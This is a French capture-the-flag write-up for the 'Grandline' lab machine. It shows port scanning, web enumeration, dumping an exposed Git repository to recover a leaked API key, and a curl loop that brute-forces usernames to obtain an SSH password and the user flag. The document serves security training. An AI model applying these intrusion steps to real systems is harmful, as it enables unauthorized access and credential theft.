> ![Grandline](/screenshots/grandline/grandline.png)
# Challenge Grandline

**Difficulté :** Medium
**Objectif :** récupérer `user.txt`

## Techniques utilisées

- Reconnaissance réseau (scan de ports)
- Énumération web (répertoires/fichiers)
- Exposition de dépôt Git (`.git/` public), extraction et analyse
  d'historique de versions
- Analyse de code source applicatif (revue de code)
- Brute force de nom d'utilisateur sur un endpoint API
- Connexion à distance authentifiée (SSH)

## Outils utilisés

- **nmap** - scan de ports et détection de services
- **curl** - interaction manuelle avec les endpoints HTTP/API
- **gobuster** - énumération de répertoires web
- **ffuf** - énumération web (tentative initiale)
- **git-dumper** - extraction d'un dépôt Git exposé publiquement
- **git log / git show** - analyse de l'historique des commits
- **ssh** - accès à distance à la machine cible
- **Boucle bash personnalisée** - automatisation du test de plusieurs
  noms d'utilisateur

## Étapes réalisées

### 1. Connexion au VPN

Connexion au réseau du lab via OpenVPN à l'aide du fichier de
configuration fourni par la plateforme.

```
sudo openvpn --config NOMVPN.ovpn
```

- `sudo` : nécessaire pour créer l'interface réseau virtuelle (tun/tap).
- `--config NOMVPN.ovpn` : fichier de configuration OpenVPN fourni par
  la plateforme, à remplacer par le nom réel du fichier.

Le terminal est resté ouvert tant que la connexion VPN devait rester
active.

### 2. Lancement de l'environnement Exegol

Exegol est un environnement de pentest conteneurisé (basé sur Docker)
qui embarque les outils nécessaires (nmap, gobuster, ffuf, etc.).

```
exegol start NOMCHOISI
```

- `NOMCHOISI` : nom donné au conteneur Exegol.

Cette commande ouvre un shell interactif à l'intérieur de
l'environnement Exegol, dans lequel toutes les commandes suivantes ont
été exécutées.


### 3. Scan réseau initial

```
sudo nmap -sV -sC IP
```

**Résultat :**

```
PORT     STATE SERVICE          VERSION
22/tcp   open  ssh              OpenSSH 10.0p2 Debian 7+deb13u4 (protocol 2.0)
8081/tcp open  blackice-icecap?
  -> Serveur Werkzeug/3.1.8 Python/3.13.5
  -> Application web nommée "Nakamas"
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

**Constat :** le port 8081 héberge une application Flask (serveur de
développement Werkzeug, pas un serveur de production), avec un thème
visuel One Piece.

> ![Scan nmap](/screenshots/grandline/nmap.png)

### 4. Énumération des répertoires web

#### a. Avec FFUF

ffuf -c -w $(fzf-wordlists) -u "http://IP:8081/FUZZ"


- `-c` : active la sortie colorée.
- `-w $(fzf-wordlists)` : sélectionne interactivement une wordlist via fzf.
- `-u "http://IP/FUZZ"` : `FUZZ` est le mot-clé remplacé dynamiquement par chaque entrée de la wordlist.

> ![Fuff](/screenshots/grandline/fuff.png)

**Résultat clé :**

**Découverte majeure :** le dossier `.git/` est exposé publiquement
(`.git/HEAD`, `.git/config`, `.git/index` tous en `Status: 200`) →
possibilité d'extraire l'intégralité du dépôt source de l'application.

D'autres routes intéressantes sont également confirmées : `api`,
`forgot` et `login`.

#### 5. Gobuster
```
gobuster dir -u http://IP:8081/ -w /usr/share/seclists/Discovery/Web-Content/common.txt -x txt,json,py,bak,env,git
```

- `dir` : mode d'énumération de répertoires/fichiers.
- `-u` : URL cible.
- `-w` : chemin vers la wordlist SecLists utilisée.
- `-x txt,json,py,bak,env,git` : extensions de fichiers à tester en
  complément des répertoires.

**Résultat :**

> ![Go buster](/screenshots/grandline/gobuster.png)

**Découverte majeure :** le dossier `.git/` est exposé publiquement
(`.git/HEAD`, `.git/config`, `.git/index` tous en `Status: 200`) →
possibilité d'extraire l'intégralité du dépôt source de l'application.
Confirmation des mêmes routes déjà repérées avec FFUF (`api`, `forgot`,
`login`), avec en plus une progression complète du scan (`100.00%`)
garantissant que l'intégralité de la wordlist a bien été testée.

### 6. Exploration manuelle du site web

```
curl http://IP:8081/
```
> ![Curl Home](/screenshots/grandline/curl_home.png)

→ Page d'accueil Bootstrap classique. Lien fonctionnel repéré dans la
navbar : `/login` (les autres liens étaient des ancres `#` factices).

> ![Page d'accueil Web](/screenshots/grandline/service_web.png)

```
curl http://IP:8081/login
```
> ![Page Login](/screenshots/grandline/curl_login.png)

→ Page de connexion sans balise `<form>` classique ni attributs
`name=` sur les champs. La logique de soumission passe par un script
JS (`/static/js/login.js`).
> ![Page Login](/screenshots/grandline/login.png)

```
curl http://IP:8081/static/js/login.js
```
> ![Page Login](/screenshots/grandline/curl_login_js.png)

→ Ce script ne gère que l'affichage (bascule login/register), aucune
logique d'appel API.

```
curl -v http://IP:8081/forgot
```
> ![Page Forgot](/screenshots/grandline/forgot_password_page.png)

→ Page "Forgot password", avec un commentaire HTML révélateur :

```html
<!---- Remove this password showing functionality ASAP ---->
```

> ![Page Forgot](/screenshots/grandline/html_commentary.png)

> ![Balise Forget.js](/screenshots/grandline/balise_script.png)

Formulaire appelant une fonction JS `api()` au submit.

```
curl http://IP:8081/static/js/forget.js
```

> ![Balise Forget.js](/screenshots/grandline/forget_js.png)

→ Révèle l'endpoint API exact :

```javascript
function api(){
    var xhttp = new XMLHttpRequest();
    var data = document.getElementById("username").value;
    xhttp.open("POST", "/api/retrieve-d-password/"+data, true);
    xhttp.setRequestHeader("Content-type", "application/json");
    xhttp.send('{"key":"NULL"}')  // Removed the API Key to stop the retrieve password functionality
}
```
### 7. Vérification manuelle de l'exposition Git

Avant d'extraire l'intégralité du dépôt, une vérification rapide
confirme que les fichiers `.git/` repérés sont bien accessibles :

```
curl http://IP:8081/.git/HEAD
```

**Résultat :**
> ![Curl .git Head](/screenshots/grandline/curl_git_head.png)

ref: refs/heads/master

```
curl http://IP:8081/.git/config
```
**Résultat :**
> ![Curl .git Config](/screenshots/grandline/curl_git_config.png)

[core]
repositoryformatversion = 0
filemode = true
bare = false
logallrefupdates = true


Ces réponses sont caractéristiques d'un dépôt Git valide et confirment
que le dossier `.git/` est bien exposé publiquement, sans qu'aucune
protection ne restreigne l'accès. Cette exposition permet d'envisager
l'extraction complète du dépôt.


### 8. Extraction et analyse du dépôt Git

```
git-dumper http://IP:8081/.git/ ./nakamas_git
cd nakamas_git
git log --oneline --all
```

- `git-dumper http://IP:8081/.git/ ./nakamas_git` : outil spécialisé
  qui récupère automatiquement l'ensemble des fichiers internes du
  dépôt Git exposé via HTTP (objets, références, config, etc, soit le
  même type de fichiers que `HEAD` et `config` vérifiés manuellement à
  l'étape précédente), puis reconstruit à partir de ces fichiers un
  véritable dépôt Git fonctionnel dans le dossier local `./nakamas_git`.
- `cd nakamas_git` : permet de se positionner dans ce dépôt reconstitué
  afin d'y utiliser les commandes Git classiques.
- `git log --oneline --all` : affiche l'historique complet des commits
  (toutes branches confondues, grâce à `--all`), sous une forme
  condensée (`--oneline` : un commit par ligne, avec son hash court et
  son message), afin de repérer rapidement des commits potentiellement
  intéressants.

**Résultat :**
> ![Git Dumper](/screenshots/grandline/git_dumper.png)

**Historique des commits :**
```
6822230 (HEAD -> master) Add local images instead of internet
c1879dc Fix the api route not being correct
0e68fc9 Redact api key
f459ecf Initial commit
```

Le commit `0e68fc9` "Redact api key" est suspect (nom
explicite laissant penser qu'une clé API a été retirée du code à un
moment donné, potentiellement encore présente dans l'historique).

```
git-dumper http://IP:8081/.git/ ./nakamas_git
cd nakamas_git
git show 0e68fc9
```

**Résultat :**
> ![Git Dumper](/screenshots/grandline/git_show.png)


**Diff révélé :**

```diff
- if(data['key']=='57db5c001c802fc4be25afb02cff9bf8'):
+ if(data['key']=='<YOUR API_KEY>'):

      if(uname=="admin"):
          return '{"username":"admin","password":"YOURADMINPASSWORD"}'
      else:
          return 'Invalid Username'
```

→ Clé API originale récupérée : `57db5c001c802fc4be25afb02cff9bf8`


Lecture du code source complet (version HEAD actuelle) pour confirmer
la logique :

```
git-dumper http://IP:8081/.git/ ./nakamas_git
cd nakamas_git
cat app.py
```

> ![Cat App.py](/screenshots/grandline/cat_app.png)


```python
@app.route('/api/retrieve-d-password/<uname>', methods=['POST'])
def info(uname):
    if(uname == ""):
        return "Username not provided"
    data = request.get_json(force=True)
    if(data['key'] == '<YOUR API_KEY>'):
        if(uname == "admin"):
            return '{"username":"admin","password":"YOURADMINPASSWORD"}'
        else:
            return 'Invalid Username'
    else:
        return "Invalid API Key"
```

**Constat important :** le code HEAD contient un placeholder (`<YOUR API_KEY>`), mais le serveur en production répond différemment ("Invalid Username" plutôt que "Invalid API Key" pour un mauvais username) preuve que le serveur exécute une version antérieure du code, non "nettoyée", où la vraie clé API (`57db5c001c802fc4be25afb02cff9bf8`) est toujours active.

Ce code explique précisément le comportement observé lors des tests
manuels sur l'API : une clé incorrecte renvoie `"Invalid API Key"`,
tandis qu'une clé correcte associée à un mauvais nom d'utilisateur
renvoie `"Invalid Username"`.


Un indice supplémentaire trouvé dans la route `/api` (présente depuis
le commit initial) :

```
curl http://IP:8081/api
```

> ![Curl API](/screenshots/grandline/curl_git_config.png)

```
API route incomplete, check your logpose or see with Nami for further instructions!
```

→ Référence au thème One Piece, orientant vers des noms de personnages
comme identifiants potentiels.


# Récapitulatif des indices et données collectées

### Cible

| Élément | Valeur |
|---|---|
| IP cible | 10.10.0.x (variable selon les redémarrages d'instance) |
| Ports ouverts | 22 (SSH), 8081 (Flask/Werkzeug - app "Nakamas") |
| Thème de l'application | One Piece |

### Routes web identifiées

| Route | Intérêt |
|---|---|
| `/` | Page d'accueil Bootstrap, lien fonctionnel vers `/login` |
| `/login` | Formulaire sans logique API (JS uniquement d'affichage) |
| `/forgot` | Contient un commentaire HTML révélateur + appelle une fonction JS `api()` |
| `/static/js/login.js` | Gère uniquement l'affichage, aucun appel API |
| `/static/js/forget.js` | Révèle l'endpoint API exact : `/api/retrieve-d-password/<uname>` (POST, JSON, champ `key`) |
| `/api` | Message : *"API route incomplete, check your logpose or see with Nami for further instructions!"* → indice thématique (Nami, personnage One Piece) |
| `.git/HEAD`, `.git/config`, `.git/index` | Dépôt Git exposé publiquement |

### Endpoint API (comportement observé)

| Payload envoyé (`key`) | Réponse serveur |
|---|---|
| `null` | 500 Internal Server Error |
| `""` (vide) | `Invalid API Key` |
| absente (`{}`) | `Invalid API Key` |
| `57db5c001c802fc4be25afb02cff9bf8` (clé Git) + `admin` | `Invalid Username` (→ clé valide) |
| traversal `../admin` dans l'URL | 404 Not Found (piste sans issue) |


### 9. Tests sur l'endpoint API (comportement de la vérification de clé)

Plusieurs tentatives de commandes curl : [Voir grandline_curl_failed](/research/grandline/grandline_curl_failed.md) .


Test avec la clé retrouvée dans l'historique Git, sur `admin` :

```
curl -X POST http://IP:8081/api/retrieve-d-password/admin -H "Content-Type: application/json" -d '{"key":"57db5c001c802fc4be25afb02cff9bf8"}'
```
→ `Invalid Username` (la clé est donc correcte sinon le serveur aurait répondu "Invalid API Key" mais `admin` n'est pas un utilisateur valide).

> ![Curl POST](/screenshots/grandline/curl_post_invalid.png)

### 10. Brute force du nom d'utilisateur

Tests individuels non concluant, pour une meilleure optimisation, mise en place d'une automatisation pour tester plusieurs nom de personnage en une commande :

Automatisation sur l'ensemble de l'équipage du Chapeau de Paille :

```
for name in zoro nami usopp sanji chopper robin franky brook admin root; do
  echo -n "$name: "
  curl -s -X POST http://IP:8081/api/retrieve-d-password/$name -H "Content-Type: application/json" -d '{"key":"57db5c001c802fc4be25afb02cff9bf8"}'
  echo
done
```

- La boucle `for name in ...` itère sur une liste de noms de
  personnages One Piece.
- Pour chaque nom, une requête POST est envoyée à l'endpoint avec la
  clé API récupérée, et la réponse est affichée précédée du nom testé.

**Résultat :**
> ![Curl Automatisation](/screenshots/grandline/automatisation_curl.png)

```
zoro: {"username":"zoro","password":"I_G07_L0S7_0Nc3_4G41n"}
nami: Invalid Username
usopp: Invalid Username
sanji: Invalid Username
chopper: Invalid Username
robin: Invalid Username
franky: Invalid Username
brook: Invalid Username
admin: Invalid Username
root: Invalid Username
```

→ Compte valide identifié : `zoro`.


### 9. Connexion SSH

Avant de se connecter, il convient de vérifier si l'empreinte de la
machine cible n'a pas changé depuis une éventuelle connexion
précédente (cas fréquent en environnement de lab, où les instances
sont régulièrement réinitialisées et génèrent alors une nouvelle clé
d'hôte SSH). Si SSH refuse la connexion avec un message de type
`Host key verification failed`, l'entrée obsolète doit d'abord être
supprimée :

```
ssh-keygen -f "/root/.ssh/known_hosts" -R "IP"
```

- `-f "/root/.ssh/known_hosts"` : cible le fichier contenant les
  empreintes des hôtes déjà rencontrés.
- `-R "IP"` : supprime (Remove) l'entrée correspondant à cette
  IP, permettant une nouvelle connexion sans conflit.

**Résultat :**
> ![Remove SSH](/screenshots/grandline/ssh_keygen.png)


Connexion réussie avec `zoro` :
```
ssh zoro@IP
```

zoro@IP's password: 
```
I_G07_L0S7_0Nc3_4G41n
```
**Résultat :**
> ![Zoro Login](/screenshots/grandline/zoro_login.png)


```
Linux grandline 6.8.0-136-generic #136-Ubuntu SMP PREEMPT_DYNAMIC ...
zoro@grandline:~$
```


### 10. Enumération du répétoire & Récupération du flag

```
ls
```

**Résultat :**
> ![ls](/screenshots/grandline/ls_zoro.png)


```
cat ~/user.txt
```

**Résultat :**
> ![Cat user.txt](/screenshots/grandline/cat_user.png)

**Flag :** `{EPI-masked-flag}`



[Voir Grandline #2](/fuzz/grandline_2.md)